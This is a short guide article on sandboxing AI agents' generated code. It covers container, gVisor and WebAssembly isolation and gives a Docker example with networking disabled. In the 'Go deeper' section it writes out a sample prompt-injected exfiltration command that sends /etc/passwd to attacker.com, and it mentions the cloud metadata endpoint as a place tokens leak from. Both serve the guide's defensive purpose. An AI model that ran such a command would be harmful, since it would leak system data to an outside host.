---
slug: sandboxing-side-effects
title: "Sandboxing Side Effects and Code Execution"
topic: safety-and-security
kind: tool
summary: "Sandbox autonomous code execution and destructive operations using containerized runtimes, gVisor, WebAssembly, and isolated networks."
tags: [security, sandboxing, docker, code-execution]
related: [defense-in-depth, least-privilege-tooling, human-in-the-loop]
---
> **In one line:** Execute agent-generated code and shell commands inside ephemeral, network-isolated sandboxes like Docker, gVisor, or WebAssembly.

## The idea

Advanced agents (such as automated data scientists or software engineers) generate and execute arbitrary Python or Bash code. Executing model-generated code directly on your host operating system or production cluster is an extreme security vulnerability.

A **Sandbox** provides an isolated, ephemeral execution environment that contains the blast radius of generated code:
1. **Ephemeral Filesystem:** Every run executes inside a fresh, temporary container. When the task finishes, the container is destroyed, wiping all artifacts.
2. **Resource Throttling:** Strict CPU, RAM, and process limits prevent fork-bombs and out-of-memory host crashes.
3. **Network Isolation:** Sandboxes have either zero internet access or are restricted via firewall allow-lists, preventing attackers from downloading malware or exfiltrating data.

| Sandboxing Technology | Isolation Strength | Startup Latency | Best Used For |
|---|---|---|---|
| **Docker / Containers** | Standard kernel isolation | 500ms – 2s | Standard code execution |
| **gVisor / Firecracker** | Hardened virtualization kernel | 50ms – 200ms | Multi-tenant untrusted execution |
| **WebAssembly (Wasm)** | Memory-safe bytecode sandbox | < 5ms | Fast client-side mathematical code |
| **E2B / Modal / Daytona** | Managed cloud agent sandboxes | Zero-infra API | Hosted cloud agent runtimes |

## See it

Executing untrusted Python code inside a restricted Docker container:

```python
import docker

def execute_in_docker_sandbox(code_snippet: str) -> str:
    client = docker.from_env()
    
    # Run in ephemeral container with no network and strict memory cap
    try:
        container = client.containers.run(
            image="python:3.11-slim",
            command=["python", "-c", code_snippet],
            network_mode="none",       # Completely disable outbound network
            mem_limit="256m",           # Cap RAM to 256MB
            nano_cpus=1000000000,       # Cap to 1 CPU core
            remove=True,                # Destroy container immediately after run
            stdout=True,
            stderr=True
        )
        return container.decode("utf-8")
    except docker.errors.ContainerError as err:
        return f"Execution failed: {err.stderr.decode('utf-8')}"
```

## Go deeper

Notice the `network_mode="none"` configuration in the Docker call above. If an attacker injects a prompt instructing the code to execute:
```bash
curl http://attacker.com/leak?data=$(cat /etc/passwd)
```
The sandboxed socket will fail instantly with a network unreachable error. Disabling outbound internet access stops 90% of data exfiltration attacks cold.

> **Tip:** For production multi-tenant agent applications, use specialized cloud sandbox providers like **E2B** or **Firecracker microVMs** rather than managing raw Docker daemons.

## Watch out

- Running Docker sandboxes with privileged flags (`--privileged`) or mounted host root filesystems.
- Allowing sandboxes to communicate with the internal AWS/GCP metadata service (`169.254.169.254`), exposing IAM cloud tokens.

## Remember

- Never execute model-generated code or shell commands on your host operating system.
- Isolate execution inside ephemeral containers with strict CPU, RAM, and timeout bounds.
- Disable outbound network access by default to prevent data exfiltration attacks.
